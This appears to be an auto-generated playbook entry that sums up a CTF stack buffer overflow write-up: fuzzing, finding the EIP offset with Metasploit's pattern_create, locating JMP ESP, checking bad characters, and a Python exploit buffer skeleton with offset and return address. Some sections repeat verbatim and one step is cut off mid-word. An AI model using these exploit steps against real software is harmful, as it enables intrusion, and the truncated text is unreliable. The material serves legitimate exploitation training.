# Buffer Overflow Guide 2 - General steps

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-04E2C7DBF5C2226F`
> Repository: ChrisPritchard/ctf-writeups
> Original path: BUFFER-OVERFLOW-2.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/BUFFER-OVERFLOW-2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Finding the offset of the EIP register when we overflow. We will overflow this with an instruction that will jump to the stack pointer (by finding other instances of JMP ESP in the code or referenced libraries, and then setting EIP to one of these addresses). At the stack pointer, past NOP padding, will be our payload code. As part of this premise, we will work out which characters get malformed in the overwriting process, so called bad chars, and then ensure our payload and the address of the JMP ESP we try to find do not contain these characters.

## Concept

Finding the offset of the EIP register when we overflow. We will overflow this with an instruction that will jump to the stack pointer (by finding other instances of JMP ESP in the code or referenced libraries, and then setting EIP to one of these addresses). At the stack pointer, past NOP padding, will be our payload code. As part of this premise, we will work out which characters get malformed in the overwriting process, so called bad chars, and then ensure our payload and the address of the JMP ESP we try to find do not contain these characters.

## Objective

Apply the documented General steps technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Fuzzing Script
- Exploit script
- General steps
- _create.rb from the metasploit framework (find / -name pattern_create.rb 2>/dev/null), and run it like so (using path from THM attackbox): /opt/metasploit-framework-5101/tools/expl

## Tools

python, strings, file

## Phases

### analysis: Recognize General steps

_create.rb from the metasploit framework (find / -name pattern_create.rb 2>/dev/null), and run it like so (using path from THM attackbox): /opt/metasploit-framework-5101/tools/exploit/pattern_create.rb -l 2400 (assuming a fail length of somewhere around 2400). Generally take approx (say last from fuzz script) and add 400.

### exploitation: General steps

Apply the documented general steps technique with challenge-specific parameters and inspect the result.

Documented artifact:
prefix = "OVERFLOW1 "
offset = 1978
overflow = "A" * offset
retn = "\xAF\x11\x50\x62"
padding = "\x90" * 16
payload = buf
postfix = ""

buffer = prefix + overflow + retn + padding + payload + postfix

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `BUFFER-OVERFLOW-2.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/BUFFER-OVERFLOW-2.md
- Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/BUFFER-OVERFLOW-2.md#general-steps

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
